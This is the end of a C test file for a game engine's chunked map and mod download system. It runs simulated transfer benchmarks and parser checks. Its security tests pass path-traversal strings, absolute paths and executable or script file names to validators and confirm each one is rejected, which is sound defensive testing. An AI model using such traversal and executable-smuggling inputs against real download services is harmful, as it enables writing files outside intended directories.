		CHECK (maxsec <= pps && sent >= pps * 10 * 9 / 10, "pps %d: %d packets in 10 s, at most %d in a second", pps, sent, maxsec);
	}
}

/* ------------------------------------------------------------------------------------------------------------------------------------ */
/*
A kpded2 download over a simulated link, client side as in the engine (cl_parse.c CL_DownloadPump / CL_DownloadBuildRequests): a packet at most
every 1000 / pps ms, one "nextdl2 a b c" per packet when the pacing allows, chunks into XDL_Chunk. The server answers each requested chunk at once;
the link carries link_kbps KB/s and takes owd ms each way; every loss_every-th chunk is lost. Returns ms, or -1.
*/
#define SIMQ	65536
typedef struct { int t, chunk; } sev_t;

static int SimXdlEx (int file_len, int owd, int link_kbps, int loss_every, int pps, int server_cap, int legacy_mode,
	int *packets, int *maxpps, int *requests)
{
	static sev_t			req[SIMQ], dat[SIMQ];
	static unsigned char	*file;
	int						nreq = 0, rh = 0, ndat = 0, dh = 0, sent_total = 0, now, last_sent = -100000, done = 0, ret;
	int						sec = 0, insec = 0;
	double					link_free = 0;
	xdl_t					x;
	dls_ctl_t				c;
	hsink_t					h;
	char					err[128];

	file = malloc (file_len);
	for (now = 0; now < file_len; now++)
		file[now] = (unsigned char)Rand ();
	memset (&x, 0, sizeof(x));
	DLS_CtlInit (&c, 0);
	c.server_cap = server_cap;
	if (legacy_mode)
		c.rate = 100;
	else
		DLS_CtlPrime (&c, 0, XDL_CHUNK, XDL_MAX_PER_PACKET);
	HInit (&h, NULL, 0);
	*packets = *maxpps = *requests = 0;
	// the header with chunk 0 arrives first
	XDL_Begin (&x, 1, 0, file_len, 0, err, 128);
	XDL_Chunk (&x, 0, file, XDL_CHUNK, 0, HSink, &h, err, 128);
	for (now = 1; now < 600000 && !done; now++)
	{
		// server
		while (rh < nreq && req[rh].t <= now)
		{
			int		ch = req[rh++].chunk;
			double	start = link_free > now ? link_free : now;

			link_free = start + (XDL_CHUNK / 1024.0) * 1000.0 / link_kbps;
			if (loss_every && ++sent_total % loss_every == 0)
				continue;
			if (ndat < SIMQ)
			{
				dat[ndat].t = (int)(link_free + owd);
				dat[ndat++].chunk = ch;
			}
		}
		// client: read every pass
		while (dh < ndat && dat[dh].t <= now)
		{
			int		ch = dat[dh++].chunk;
			int		len = ch < x.nchunks - 1 ? XDL_CHUNK : file_len - ch * XDL_CHUNK;

			ret = XDL_Chunk (&x, ch, file + ch * XDL_CHUNK, len, now, HSink, &h, err, 128);
			if (ret == XDL_DONE)
				done = now;
		}
		if (done)
			break;
		// client: send at most pps packets a second
		if (!DLS_PacketDue (now, last_sent, pps))
			continue;
		{
			int		picks[XDL_MAX_PER_PACKET], resent, n = 0, i, w = DLS_CtlWindow (&c, 1), avail;

			if (legacy_mode)
			{
				if (!DLS_CtlDue (&c, now))
					continue;
				avail = XDL_PER_PACKET;
			}
			else
			{
				avail = DLS_CtlAvail (&c, now, XDL_CHUNK, XDL_MAX_PER_PACKET);
				if (avail <= 0)
					continue;
			}
			c.rtt = x.rtt;
			n = DLS_PickChunks (x.nchunks - x.next, x.got + x.next, x.reqtime + x.next, now, DLS_CtlTimeout (&c), w, avail, 1, picks, &resent);
			for (i = 0; i < n; i++)
				picks[i] += x.next;
			if (!legacy_mode)
				DLS_CtlSpend (&c, n, XDL_CHUNK);
			DLS_CtlCount (&c, n, resent, w);
			for (i = 0; i < n && nreq < SIMQ; i++)
			{
				req[nreq].t = now + owd;
				req[nreq++].chunk = picks[i];
			}
			*requests += n;
			if (n)
			{
				last_sent = now;
				(*packets)++;
				if (now / 1000 != sec)
				{
					sec = now / 1000;
					insec = 0;
				}
				if (++insec > *maxpps)
					*maxpps = insec;
			}
		}
	}
	CHECK (!done || h.n == file_len, "the whole file arrived (%d of %d)", h.n, file_len);
	XDL_Free (&x);
	free (file);
	return done ? done : -1;
}

static void TestSimXdl (void)
{
	int		t_old, t_stock_srv, t_new, t, packets, maxpps, req;
	int		len = 4 * 1024 * 1024;		// 4 MB BSP benchmark

	// Before vs After on 4 MB transfer over 40 ms WAN, 4 MB/s link
	t_old = SimXdlEx (len, 20, 4096, 0, 60, 1000, 1, &packets, &maxpps, &req);
	t_stock_srv = SimXdlEx (len, 20, 4096, 0, DLS_DEFAULT_PPS, 1000, 0, &packets, &maxpps, &req);
	t_new = SimXdlEx (len, 20, 4096, 0, DLS_DEFAULT_PPS, 4000, 0, &packets, &maxpps, &req);
	printf ("4 MB BSP benchmark (40 ms RTT, 4 MB/s link):\n");
	printf ("  BEFORE (60 pps x 3 chunks, 100 KB/s start):            %5d ms (%.0f KB/s)\n", t_old, t_old > 0 ? len / 1.024 / t_old : 0);
	printf ("  AFTER vs stock kpded2 (dlr 1000, dynamic batch):       %5d ms (%.0f KB/s, %.1fx speedup)\n",
		t_stock_srv, t_stock_srv > 0 ? len / 1.024 / t_stock_srv : 0, t_stock_srv > 0 ? (double)t_old / t_stock_srv : 0);
	printf ("  AFTER vs upgraded kpded2 (dlr 4000, dynamic batch):    %5d ms (%.0f KB/s, %.1fx speedup, %d pkts, max %d pps)\n",
		t_new, t_new > 0 ? len / 1.024 / t_new : 0, t_new > 0 ? (double)t_old / t_new : 0, packets, maxpps);

	CHECK (t_old > 0 && t_stock_srv > 0 && t_new > 0, "all 4 MB benchmark runs complete");
	CHECK (maxpps <= DLS_DEFAULT_PPS, "completes under %d packets/sec (%d)", DLS_DEFAULT_PPS, maxpps);
	CHECK (t_old > 3 * t_stock_srv, "client speedup alone is >3x vs stock kpded2 (%d vs %d ms)", t_old, t_stock_srv);
	CHECK (t_old > 6 * t_new, "client+kpded2 speedup is >6x (%d vs %d ms)", t_old, t_new);
	CHECK (len / 1.024 / t_new > 1800, "4 MB WAN averages >1800 KB/s (%.0f KB/s)", len / 1.024 / t_new);

	// LAN (2 ms RTT, 10 MB/s link, 4 MB transfer)
	t = SimXdlEx (len, 1, 10240, 0, DLS_DEFAULT_PPS, 4000, 0, &packets, &maxpps, &req);
	printf ("  LAN (2 ms RTT, 10 MB/s link, dlr 4000):                %5d ms (%.0f KB/s, max %d pps)\n",
		t, t > 0 ? len / 1.024 / t : 0, maxpps);
	CHECK (t > 0 && len / 1.024 / t > 2500 && maxpps <= DLS_DEFAULT_PPS, "LAN 4 MB averages >2500 KB/s (%.0f KB/s)", len / 1.024 / t);

	// Legacy download_pps 60 user config still gets huge speedup via dynamic multi-chunk batching
	t = SimXdlEx (len, 20, 4096, 0, 60, 4000, 0, &packets, &maxpps, &req);
	printf ("  Legacy download_pps 60 (dynamic batch, dlr 4000):      %5d ms (%.0f KB/s, max %d pps)\n",
		t, t > 0 ? len / 1.024 / t : 0, maxpps);
	CHECK (t > 0 && maxpps <= 60 && len / 1.024 / t > 1200, "legacy 60 pps still >1200 KB/s (%.0f KB/s)", len / 1.024 / t);

	// 4% packet loss: congestion backoff keeps transfer reliable without meltdown
	t = SimXdlEx (2 * 1024 * 1024, 20, 4096, 25, DLS_DEFAULT_PPS, 4000, 0, &packets, &maxpps, &req);
	printf ("  2 MB with 4%% loss (40 ms RTT):                         %5d ms (%.0f KB/s), %d reqs for %d chunks\n",
		t, t > 0 ? (2 * 1024 * 1024) / 1.024 / t : 0, req, (2 * 1024 * 1024 + XDL_CHUNK - 1) / XDL_CHUNK);
	CHECK (t > 0 && maxpps <= DLS_DEFAULT_PPS, "4%% loss completes under %d pps", DLS_DEFAULT_PPS);

	// Far server (300 ms RTT)
	t = SimXdlEx (2 * 1024 * 1024, 150, 4096, 0, DLS_DEFAULT_PPS, 4000, 0, &packets, &maxpps, &req);
	printf ("  2 MB far WAN (300 ms RTT):                             %5d ms (%.0f KB/s)\n",
		t, t > 0 ? (2 * 1024 * 1024) / 1.024 / t : 0);
	CHECK (t > 0 && (2 * 1024 * 1024) / 1.024 / t > 500, "300 ms RTT averages >500 KB/s (%.0f KB/s)", (2 * 1024 * 1024) / 1.024 / t);

	// Constrained 100 KB/s link: congestion controller backs off cleanly without starving
	t = SimXdlEx (1 * 1024 * 1024, 20, 100, 0, DLS_DEFAULT_PPS, 4000, 0, &packets, &maxpps, &req);
	printf ("  1 MB on slow 100 KB/s link:                            %5d ms (%.0f KB/s)\n",
		t, t > 0 ? (1 * 1024 * 1024) / 1.024 / t : 0);
	CHECK (t > 0 && (1 * 1024 * 1024) / 1.024 / t > 70, "slow 100 KB/s link filled cleanly (%.0f KB/s)", (1 * 1024 * 1024) / 1.024 / t);

	// download_pps 30 cap respected
	t = SimXdlEx (2 * 1024 * 1024, 20, 4096, 0, 30, 4000, 0, &packets, &maxpps, &req);
	printf ("  2 MB at download_pps 30:                               %5d ms (%.0f KB/s, max %d pps)\n",
		t, t > 0 ? (2 * 1024 * 1024) / 1.024 / t : 0, maxpps);
	CHECK (t > 0 && maxpps <= 30, "download_pps 30 holds (%d)", maxpps);
}

static void TestModStackAndSecurity (void)
{
	xdl_pcmd_t	p;
	char		moddir[64];
	const char	*rel = NULL;
	const char	strs[7][64] = {
		"@kpx/pak0.pak",
		"@packs/hd/maps/m.bsp",
		"@packs/hd/pak1.pak",
		"@kpx/ragdoll.rgt",
		"@kpx/pak0.pak",
		"pak2.pak",
		"@ragdoll/sv_plugin.dll"
	};
	char		paks[8][64];
	char		mfiles[8][64];
	int			np, nm;

	CHECK (XDL_ParsePatchCmd ("\x7fp modstack kpx;ragdoll\n", &p) == XDL_P_MODSTACK && strcmp (p.text, "kpx;ragdoll") == 0,
		"modstack command parsed");
	CHECK (XDL_ParsePatchCmd ("\x7fp modstack -\n", &p) == XDL_P_MODSTACK && strcmp (p.text, "-") == 0,
		"modstack clear parsed");
	CHECK (XDL_ParsePatchCmd ("\x7fp rgt ragdoll.rgt\n", &p) == XDL_P_RGT && strcmp (p.text, "ragdoll.rgt") == 0,
		"rgt command parsed");
	CHECK (XDL_ParsePatchCmd ("\x7fp ckicklock 1\n", &p) == XDL_P_KPXFX
		&& strcmp (p.text, "ckicklock") == 0 && p.args && atoi (p.args) == 1,
		"ckicklock 1 command parsed");
	CHECK (XDL_ParsePatchCmd ("\x7fp ckicklock 0\n", &p) == XDL_P_KPXFX
		&& strcmp (p.text, "ckicklock") == 0 && p.args && atoi (p.args) == 0,
		"ckicklock 0 command parsed");

	CHECK (DLS_ModDirSafe ("kpx") && DLS_ModDirSafe ("ragdoll") && DLS_ModDirSafe ("packs/hd_v1"),
		"safe moddirs accepted");
	CHECK (!DLS_ModDirSafe ("main") && !DLS_ModDirSafe ("packs") && !DLS_ModDirSafe ("..") &&
		!DLS_ModDirSafe ("other/sub") && !DLS_ModDirSafe ("a/b/c") && !DLS_ModDirSafe ("bad:dir"),
		"unsafe moddirs rejected");

	CHECK (DLS_SplitModPath ("@kpx/pak0.pak", moddir, sizeof(moddir), &rel) &&
		strcmp (moddir, "kpx") == 0 && strcmp (rel, "pak0.pak") == 0, "split @kpx/pak0.pak");
	CHECK (DLS_SplitModPath ("@packs/hd/maps/m.bsp", moddir, sizeof(moddir), &rel) &&
		strcmp (moddir, "packs/hd") == 0 && strcmp (rel, "maps/m.bsp") == 0, "split @packs/hd/maps/m.bsp");
	CHECK (!DLS_SplitModPath ("@main/pak0.pak", moddir, sizeof(moddir), &rel), "split rejects main");

	CHECK (DLS_DownloadPathSafe ("@kpx/pak0.pak") && DLS_DownloadPathSafe ("@packs/hd/maps/m.bsp") &&
		DLS_DownloadPathSafe ("ragdoll.rgt") && DLS_DownloadPathSafe ("maps/kpdm1.bsp"),
		"safe download paths accepted");
	CHECK (!DLS_DownloadPathSafe ("@ragdoll/sv_plugin.dll") && !DLS_DownloadPathSafe ("gamex86.dll") &&
		!DLS_DownloadPathSafe ("@kpx/run.exe") && !DLS_DownloadPathSafe ("@kpx/script.bat") &&
		!DLS_DownloadPathSafe ("@kpx/a.ps1") && !DLS_DownloadPathSafe ("@kpx/../evil.txt") &&
		!DLS_DownloadPathSafe ("/abs/path.tga") && !DLS_DownloadPathSafe ("C:\\bad.tga"),
		"unsafe download paths and executables rejected");

	np = DLS_CollectPaks (strs, 7, paks, 8);
	CHECK (np == 3 && strcmp (paks[0], "@kpx/pak0.pak") == 0 && strcmp (paks[1], "@packs/hd/pak1.pak") == 0 &&
		strcmp (paks[2], "pak2.pak") == 0, "DLS_CollectPaks collects deduplicated @moddir & root paks (%d)", np);

	nm = DLS_CollectModFiles (strs, 7, mfiles, 8);
	CHECK (nm == 2 && strcmp (mfiles[0], "@packs/hd/maps/m.bsp") == 0 && strcmp (mfiles[1], "@kpx/ragdoll.rgt") == 0,
		"DLS_CollectModFiles excludes paks and .dll entries (%d)", nm);

	// Actor body-part MDX detection and CS_MODELSKINS path formatting (parity with Mod_FindActorSkin)
	CHECK (DLS_IsActorBodyPartMdx ("models/actors/runt/head.mdx") &&
		DLS_IsActorBodyPartMdx ("models/actors/runt/legs.mdx") &&
		DLS_IsActorBodyPartMdx ("models/actors/thug/body.mdx") &&
		DLS_IsActorBodyPartMdx ("models/actors/thug/bald_head.mdx") &&
		DLS_IsActorBodyPartMdx ("players/male_thug/head.mdx"),
		"DLS_IsActorBodyPartMdx detects actor/player body parts");
	CHECK (!DLS_IsActorBodyPartMdx ("models/actors/runt/cigar.mdx") &&
		!DLS_IsActorBodyPartMdx ("models/actors/thug/fedora.mdx") &&
		!DLS_IsActorBodyPartMdx ("models/weapons/shotgun/shotgun.mdx") &&
		!DLS_IsActorBodyPartMdx ("models/props/crate/tris.md2"),
		"DLS_IsActorBodyPartMdx keeps non-body-part MDXs");

	{
		char	out[128];

		CHECK (DLS_FormatModelSkinPath ("models/actors/runt/head.mdx", "sno", out, sizeof(out)) &&
			strcmp (out, "models/actors/runt/head_sno.tga") == 0, "runt head sno -> %s", out);
		CHECK (DLS_FormatModelSkinPath ("models/actors/runt/body.mdx", "sno", out, sizeof(out)) &&
			strcmp (out, "models/actors/runt/body_sno.tga") == 0, "runt body sno -> %s", out);
		CHECK (DLS_FormatModelSkinPath ("models/actors/runt/legs.mdx", "sno", out, sizeof(out)) &&
			strcmp (out, "models/actors/thug/legs_sno.tga") == 0, "runt legs redirects to thug -> %s", out);
		CHECK (DLS_FormatModelSkinPath ("models/actors/thug/head.mdx", "sno", out, sizeof(out)) &&
			strcmp (out, "models/actors/thug/head_sno.tga") == 0, "thug head sno -> %s", out);
		CHECK (DLS_FormatModelSkinPath ("models/actors/shorty/body.mdx", "001", out, sizeof(out)) &&
			strcmp (out, "models/actors/runt/body_001.tga") == 0, "shorty body -> runt -> %s", out);
		CHECK (DLS_FormatModelSkinPath ("models/actors/shorty/legs.mdx", "001", out, sizeof(out)) &&
			strcmp (out, "models/actors/thug/legs_001.tga") == 0, "shorty legs -> thug -> %s", out);
		CHECK (DLS_FormatModelSkinPath ("models/actors/punk/bald_head.mdx", "002", out, sizeof(out)) &&
			strcmp (out, "models/actors/thug/head_002.tga") == 0, "punk bald_head -> thug head -> %s", out);
		CHECK (DLS_FormatModelSkinPath ("models/actors/whore/pony_head.mdx", "003", out, sizeof(out)) &&
			strcmp (out, "models/actors/bitch/head_003.tga") == 0, "whore pony_head -> bitch head -> %s", out);
		CHECK (!DLS_FormatModelSkinPath ("models/actors/runt/head.mdx", "../", out, sizeof(out)) &&
			!DLS_FormatModelSkinPath ("models/actors/runt/head.mdx", "a/b", out, sizeof(out)) &&
			!DLS_FormatModelSkinPath ("*1", "sno", out, sizeof(out)),
			"DLS_FormatModelSkinPath rejects unsafe codes and brush models");
	}
}

int main (void)
{
	TestInflateVectors ();
	TestInflateHandMade ();
	TestXdl ();
	TestCommands ();
	TestPicker ();
	TestController ();
	TestPps ();
	TestSimXdl ();
	TestModStackAndSecurity ();
	printf ("%i checks, %i failures\n", checks, failures);
	return failures ? 1 : 0;
}
